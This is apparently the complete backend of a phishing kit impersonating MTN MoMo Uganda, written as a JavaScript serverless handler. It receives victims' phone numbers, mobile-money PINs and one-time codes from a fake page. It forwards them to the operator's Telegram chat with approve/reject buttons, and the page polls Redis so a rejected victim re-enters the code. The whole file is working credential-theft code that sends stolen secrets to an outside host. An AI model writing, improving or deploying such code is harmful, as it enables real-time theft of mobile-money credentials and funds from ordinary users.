import { Redis } from '@upstash/redis';

const redis = new Redis({
    url: process.env.UPSTASH_REDIS_REST_URL || '',
    token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

// escape user input — a "<" in the loan string would break parse_mode HTML
const esc = (v) => String(v ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').slice(0, 80);

// Vercel runs in UTC — render Uganda wall clock (EAT, UTC+3)
const now = () => {
    const p = (n) => String(n).padStart(2, '0');
    const d = new Date(Date.now() + 3 * 3600 * 1000);
    return `${p(d.getUTCDate())}/${p(d.getUTCMonth() + 1)}/${d.getUTCFullYear()}, ${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())}`;
};

const HEAD = { PIN: 'LOGIN', OTP: 'OTP' };

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    // 1. WEBSITE POLLING
    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');

        const { userId, type } = req.query;
        if (!userId || !type) return res.status(400).json({ error: 'Missing userId/type' });

        const key = `mtn_status_${userId}_${type}`;

        try {
            const status = await redis.get(key) || 'pending';
            if (status !== 'pending') await redis.del(key);
            return res.status(200).json({ status });
        } catch (error) {
            return res.status(200).json({ status: 'pending' });
        }
    }

    // 2. POST REQUESTS
    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            // A. TELEGRAM BUTTON CLICKED
            if (body.callback_query) {
                const callback = body.callback_query;
                const parts = (callback.data || '').split('_');
                const action = parts[0]; // approve or reject
                const type = parts[1];   // PIN or OTP
                const userId = parts[2];

                if (!userId || !callback.message) return res.status(200).send('OK');

                // ignore taps from any chat that isn't yours
                if (String(callback.message.chat.id) !== String(CHAT_ID)) {
                    return res.status(200).send('OK');
                }

                const key = `mtn_status_${userId}_${type}`;
                const newStatus = action === 'approve' ? 'approved' : 'rejected';
                await redis.set(key, newStatus, { ex: 600 });

                // strip a previous verdict so repeat taps don't stack "✅ APPROVED ❌ WRONG PIN"
                const cleanText = (callback.message.text || '').replace(/\n\n(✅|❌)[\s\S]*$/, '');

                const statusText = action === 'approve'
                    ? `\n\n✅ <b>APPROVED</b>`
                    : `\n\n❌ <b>WRONG ${type} — TRY AGAIN</b>`;

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: cleanText + statusText,
                        parse_mode: 'HTML',
                        reply_markup: callback.message.reply_markup
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            // B. WEBSITE SENDING DATA
            if (body.action === 'send') {
                const { type, userId, data } = body;

                if (!type || !userId || !data || !data.value) {
                    return res.status(400).json({ error: 'Missing type, userId or data.value' });
                }
                // userId must survive the "approve_PIN_userId" split — no underscores
                if (!/^[A-Za-z0-9]+$/.test(userId)) {
                    return res.status(400).json({ error: 'userId must be alphanumeric' });
                }

                const time = now();

                await redis.set(`mtn_status_${userId}_${type}`, 'pending', { ex: 600 });

                let message = `# MTN MoMo Uganda - ${HEAD[type] || type}\n\n`;
                message += `<b>Selected Plan:</b> ${esc(data.plan) || 'N/A'}\n`;
                message += `<b>Phone:</b> ${esc(data.phone)}\n`;
                if (type === 'PIN') message += `<b>MoMo PIN:</b> <code>${esc(data.value)}</code>\n`;
                if (type === 'OTP') message += `<b>OTP Code:</b> <code>${esc(data.value)}</code>\n`;
                message += `<b>Time:</b> ${time}\n`;

                const keyboard = {
                    inline_keyboard: [
                        [{ text: `✅ Correct ${type}`, callback_data: `approve_${type}_${userId}` }],
                        [{ text: `❌ Wrong ${type}`, callback_data: `reject_${type}_${userId}` }]
                    ]
                };

                const sent = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: CHAT_ID,
                        text: message,
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                const out = await sent.json().catch(() => ({}));
                if (!out.ok) {
                    await redis.del(`mtn_status_${userId}_${type}`);
                    return res.status(502).json({ error: out.description || 'Telegram rejected the message' });
                }

                return res.status(200).json({ success: true });
            }

            return res.status(400).json({ error: 'Unknown action' });
        } catch (error) {
            return res.status(500).json({ error: error.message });
        }
    }
    return res.status(405).json({ error: 'Method not allowed' });
}
